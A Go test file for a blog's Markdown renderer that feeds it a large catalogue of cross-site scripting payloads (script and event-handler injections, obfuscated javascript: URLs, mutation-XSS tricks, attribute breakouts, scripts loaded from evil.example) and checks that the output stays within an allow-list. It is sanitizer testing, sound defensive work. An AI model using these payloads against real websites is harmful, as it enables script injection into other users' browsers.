package render_test

import (
	"strings"
	"testing"

	"golang.org/x/net/html"

	"github.com/bluenyang/my-blog/apps/server/internal/render"
)

// hostile의 결과는 checkContract가 허용 목록으로 검사한다.
var hostile = []struct{ name, md string }{
	{"script", `<script>alert(1)</script>`},
	{"script case and space", "<ScRiPt\n>alert(1)</sCrIpT\t>"},
	{"script self closing", `<script/src=//evil.example/x.js></script>`},
	{"script split", `<scr<script>ipt>alert(1)</scr</script>ipt>`},
	{"script unclosed", `<script src=//evil.example/x.js`},
	{"style", `<style>@import url(//evil.example)</style>`},
	{"style breakout", `<style><!--</style><img src=x onerror=alert(1)>--></style>`},
	{"iframe", `<iframe srcdoc="<script>alert(1)</script>" src="javascript:alert(1)"></iframe>`},
	{"svg onload", `<svg onload=alert(1)><script>alert(1)</script></svg>`},
	{"svg animate", `<svg><a><animate attributeName=href values=javascript:alert(1) /><text>x</text></a></svg>`},
	{"svg use", `<svg><use href="data:image/svg+xml,<svg id=x onload=alert(1)>#x"/></svg>`},
	{"math", `<math><mtext></mtext><maction actiontype="statusline" xlink:href="javascript:alert(1)">x</maction></math>`},
	{"object embed", `<object data="javascript:alert(1)"></object><embed src="javascript:alert(1)">`},
	{"form", `<form action="javascript:alert(1)"><input name=a><button formaction="javascript:alert(1)">x</button></form>`},
	{"input", `<input type="checkbox" checked disabled autofocus onfocus=alert(1)>`},
	{"meta base link", `<meta http-equiv=refresh content="0;url=//evil.example"><base href="//evil.example/"><link rel=stylesheet href=//evil.example>`},
	{"template", `<template><img src=x onerror=alert(1)></template>`},
	{"raw img", `<img src=x onerror=alert(1)>`},
	{"raw img as image tag", `<image src=x onerror=alert(1)>`},
	{"raw img allowed looking", `<img src="/media/a.webp" alt="" width="1" height="1" loading="lazy" decoding="async">`},
	{"picture", `<picture><source srcset="//evil.example/x"><img src=x></picture><video poster=x src=x><audio src=x>`},
	{"on attributes", `<td onclick=alert(1)>x</td><a href="/a" onmouseover="alert(1)">x</a><details ontoggle=alert(1) open><summary onclick=alert(1)>x</summary></details><mark onpointerenter=alert(1)>x</mark>`},
	{"slash attributes", `<a/href="/a"/onclick=alert(1)>x</a>`},
	{"style attribute", `<u style="position:fixed;inset:0">x</u>`},

	{"javascript raw", `<a href="javascript:alert(1)">x</a>`},
	{"javascript raw case", `<a href="JaVaScRiPt:alert(1)">x</a>`},
	{"javascript raw controls", "<a href=\"\x01 java\tscr\nipt:alert(1)\">x</a>"},
	{"javascript raw entities", `<a href="&#106;avascript&colon;alert(1)">x</a><a href="java&Tab;script&NewLine;:alert(1)">x</a><a href="&#x6A&#x61vascript:alert(1)">x</a>`},
	{"javascript link", `[x](javascript:alert(1)) [x](<java	script:alert(1)>) [x](JAVASCRIPT:alert(1))`},
	{"javascript link entities", `[x](&#106;avascript:alert(1)) [x](javascript&colon;alert(1)) [x](java&#10;script:alert(1)) [x](&#1;javascript:alert(1))`},
	{"javascript reference", "[x][r]\n\n[r]: javascript:alert(1)"},
	{"javascript autolink", `<javascript:alert(1)>`},
	{"data vbscript", `[x](data:text/html;base64,PHNjcmlwdD4=) [x](vbscript:msgbox) [x](file:///etc/passwd) [x](blob:x) <a href="DATA:text/html,x">x</a>`},
	{"href breakout", `[x](/a"onclick="alert(1)) [x](</a" onclick="alert(1)>) <a href='/a" onclick="alert(1)'>x</a>`},
	{"autolink breakout", `<https://example.org/"onclick="alert(1)> https://example.org/"onclick="alert(1)`},
	{"link title", `[x](/a "\" onclick=\"alert(1)") [x](/a '<script>alert(1)</script>')`},

	{"image alt", `![" onerror="alert(1)](a) ![<script>alert(1)</script>](a) ![&quot; onerror=&quot;alert(1)](a)`},
	{"image title alone", `![x](a "\"><script>alert(1)</script>")`},
	{"image title entity", `![x](a "&lt;/figcaption&gt;&lt;script&gt;alert(1)&lt;/script&gt;")`},
	{"image src", `![x](javascript:alert(1)) ![x](a"onerror="alert(1)) ![x](<a" onerror="alert(1)>)`},
	{"image unresolved alt", `![<img src=x onerror=alert(1)>](missing) ![&lt;script&gt;alert(1)&lt;/script&gt;](missing)`},

	{"code info", "```go\" onclick=\"alert(1)\nx\n```"},
	{"code info tag", "```\"><script>alert(1)</script>\nx\n```"},
	{"code info entity", "```go&quot;&#32;onclick=&quot;alert(1)\nx\n```"},
	{"code info class", "```go class=\"evil\" style=\"x\" data-callout=\"note\"\nx\n```"},
	{"code filename", "```go [x\" onclick=\"alert(1)]\nx\n```"},
	{"code filename tag", "```go [x\"><script>alert(1)</script>]\nx\n```"},
	{"code filename entity", "```go [x&quot; onclick=&quot;alert(1)]\nx\n```"},
	{"code breakout", "```\n</code></pre><script>alert(1)</script>\n```"},
	{"code breakout highlighted", "```html\n</code></pre><script>alert(1)</script><!--\n```"},
	{"inline code breakout", "`</code><script>alert(1)</script>`"},
	{"callout kind", "> [!NOTE\" onclick=\"alert(1)]\n> x"},
	{"callout kind tag", "> [!<script>alert(1)</script>]\n> x"},
	{"callout kind newline", "> [!NOTE\n> ] x"},
	{"group columns", "::prose-img-grid{columns=\"2\\\" onclick=\\\"alert(1)\"}\n![x](a)\n::"},
	{"group columns tag", "::prose-img-grid{columns=\"<script>alert(1)</script>\"}\n![x](a)\n::"},
	{"group name", "::<script>alert(1)</script>\n::"},
	{"heading", `# <h2 id="x" onclick=alert(1)> {#evil onclick=alert(1) .evil}`},
	{"footnote name", "x[^\"><script>alert(1)</script>]\n\n[^\"><script>alert(1)</script>]: <img src=x onerror=alert(1)>"},
	{"table alignment", "|a|\n|:-:\" onclick=\"alert(1)|\n|b|\n\n|<td onclick=alert(1)>|\n|:-:|\n|</td></table><script>alert(1)</script>|"},

	{"comment", `<!-- x --><!--><img src=x onerror=alert(1)>--><!--[if IE]><script>alert(1)</script><![endif]-->`},
	{"comment breakout", `<!--<img src="--><img src=x onerror=alert(1)//">`},
	{"cdata", `<![CDATA[<script>alert(1)</script>]]><svg><![CDATA[><img src=x onerror=alert(1)>]]></svg>`},
	{"processing instruction", `<?xml version="1.0"?><?php echo 1 ?><!DOCTYPE html><!ELEMENT x>`},
	{"mxss noscript", `<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>`},
	{"mxss math", `<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=alert(1)&gt;"></table></mtext></math>`},
	{"mxss form", `<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)></style></form>`},
	{"mxss svg style", `<svg></p><style><a id="</style><img src=1 onerror=alert(1)>"></style></svg>`},
	{"mxss table", `<table><a href="/a"><table><a href="/b"></table><td><script>alert(1)</script></td></table>`},
	{"mxss raw text", `<textarea><a title="</textarea><img src=x onerror=alert(1)>"></textarea><title><a title="</title><img src=x onerror=alert(1)>"></title><xmp><a title="</xmp><img src=x onerror=alert(1)>"></xmp>`},
	{"mxss select", `<select><style></select><img src=x onerror=alert(1)></style></select>`},
	{"plaintext", `<plaintext><img src=x onerror=alert(1)>`},
	{"null byte", "<scr\x00ipt>alert(1)</scr\x00ipt><a href=\"java\x00script:alert(1)\">x</a>"},
	{"invalid utf-8", "<a href=\"\xff\xfejavascript:alert(1)\">x\xff</a> \xc0\xbcscript\xc0\xbe"},
	{"unclosed attribute", `<a href="/a" onclick="alert(1)`},
	{"forged hooks", forgedHooks},
}

// 작성자가 HTML로 직접 훅을 만들면 계약에 있는 값이라도 남지 않아야 한다.
const forgedHooks = `<aside data-callout="note" class="bn-card" id="x">가</aside>` +
	`<div data-image-group="2" style="x">나</div><section data-footnotes><ol><li id="fn-1">다</li></ol></section>` +
	`<pre data-lang="go" data-filename="a.go"><code class="k" data-lang="go"><span class="k">라</span></code></pre>` +
	`<h2 id="위치">마</h2><a id="fnref-1" href="#fn-1" class="x" name="y">바</a>` +
	`<table id="x" data-align="left"><tr class="x"><th data-align="center" id="y" class="z">사</th></tr></table>` +
	`<figure><img src="/media/a.webp"><figcaption>아</figcaption></figure><input type="checkbox" checked disabled>`

func TestHostileInput(t *testing.T) {
	t.Parallel()
	r := render.New()
	indent := func(prefix, md string) string { return prefix + strings.ReplaceAll(md, "\n", "\n"+prefix) }
	places := []struct {
		name string
		put  func(string) string
	}{
		{"alone", func(md string) string { return md }},
		{"in text", func(md string) string { return "앞 " + md + " 뒤" }},
		{"in quote", func(md string) string { return indent("> ", md) }},
		{"in callout", func(md string) string { return "> [!NOTE]\n" + indent("> ", md) }},
		{"in list", func(md string) string { return "- x\n\n" + indent("  ", md) }},
		{"in heading", func(md string) string { return "## " + md }},
		{"in cell", func(md string) string { return "|a|b|\n|-|:-:|\n|" + md + "|x|" }},
		{"in link", func(md string) string { return "[" + md + "](/a)" }},
		{"in alt", func(md string) string { return "![" + md + "](a)" }},
		{"in group", func(md string) string { return "::prose-img-grid\n" + md + "\n\n::" }},
		{"in raw table", func(md string) string { return "<table><tr><td>\n\n" + md + "\n\n</td></tr></table>" }},
		{"in raw attribute", func(md string) string { return `<a href="/a" title="` + md + `">x</a>` }},
		{"in footnote", func(md string) string { return "x[^1]\n\n[^1]: " + md }},
		{"after open tags", func(md string) string { return "<details><u><kbd>\n\n" + md }},
	}
	for _, tt := range hostile {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()
			for _, place := range places {
				t.Run(place.name, func(t *testing.T) {
					renderTwice(t, r, place.put(tt.md))
				})
			}
		})
	}
}

func TestForgedHooks(t *testing.T) {
	t.Parallel()
	r := render.New()
	for name, md := range map[string]string{"block": forgedHooks, "inline": "앞 " + forgedHooks} {
		result := mustRender(t, r, md)
		root, err := parseFragment(result.HTML)
		if err != nil {
			t.Fatal(err)
		}
		for node := range root.Descendants() {
			for _, a := range node.Attr {
				if node.Data != "a" || a.Key != "href" {
					t.Errorf("%s: forged %s=%q is left on <%s>", name, a.Key, a.Val, node.Data)
				}
			}
			switch node.Data {
			case "aside", "div", "section", "pre", "span", "h2", "img", "figure", "input":
				if node.Type == html.ElementNode {
					t.Errorf("%s: forged <%s> is left", name, node.Data)
				}
			}
		}
		if got := strings.Join(strings.Fields(textOf(root)), ""); got != strings.TrimPrefix("앞가나다라마바사아", map[string]string{"block": "앞"}[name]) {
			t.Errorf("%s: text = %q", name, got)
		}
		if len(result.TOC) > 0 {
			t.Errorf("%s: forged heading is in the toc: %+v", name, result.TOC)
		}
	}
}

// 이 세 태그는 안의 글자까지 없앤다.
func TestDropsContents(t *testing.T) {
	t.Parallel()
	r := render.New()
	for _, tag := range []string{"script", "style", "iframe", "SCRIPT", "Style"} {
		for _, md := range []string{"앞<" + tag + ">숨김 <b>x</b></" + tag + ">뒤", "<" + tag + ">\n숨김\n</" + tag + ">\n\n앞뒤"} {
			if got := strings.TrimSpace(mustRender(t, r, md).HTML); got != "<p>앞뒤</p>" {
				t.Errorf("render %q = %s", md, got)
			}
		}
	}
}

// 주소를 바꾸는 쪽에 잘못된 값이 섞여 있어도 본문에 위험한 주소가 나가면 안 된다.
func TestUnsafeResolver(t *testing.T) {
	t.Parallel()
	r := render.New()
	for _, src := range []string{"javascript:alert(1)", " javascript:alert(1)", "java\tscript:alert(1)", "data:image/svg+xml,x", "", `/a" onerror="alert(1)`, "/a b"} {
		result, err := r.Render("![글](a)", func(string) (render.Image, bool) {
			return render.Image{URL: src, Width: 1, Height: 1}, true
		})
		if err != nil {
			t.Fatal(err)
		}
		if strings.TrimSpace(result.HTML) != "<p>글</p>" || len(result.UnresolvedImages) != 1 {
			t.Errorf("url %q: html = %s, unresolved = %q", src, result.HTML, result.UnresolvedImages)
		}
	}
	for _, size := range [][2]int{{0, 1}, {1, 0}, {-1, 1}} {
		result, err := r.Render("![글](a)", func(string) (render.Image, bool) {
			return render.Image{URL: "/a", Width: size[0], Height: size[1]}, true
		})
		if err != nil {
			t.Fatal(err)
		}
		if strings.Contains(result.HTML, "<img") {
			t.Errorf("size %v: html = %s", size, result.HTML)
		}
	}
	for _, srcset := range []string{"javascript:alert(1) 1x", "/a 1w, data:x 2w", `/a" onerror="alert(1) 1x`, "/a 1q", "/a 1w 2w", ","} {
		result, err := r.Render("![글](a)", func(string) (render.Image, bool) {
			return render.Image{URL: "/a", Srcset: srcset, Width: 1, Height: 1}, true
		})
		if err != nil {
			t.Fatal(err)
		}
		if seen := (images{"/a": {URL: "/a", Width: 1, Height: 1}}); len(checkContract(result, seen)) > 0 {
			t.Errorf("srcset %q: %v", srcset, checkContract(result, seen))
		}
	}
}
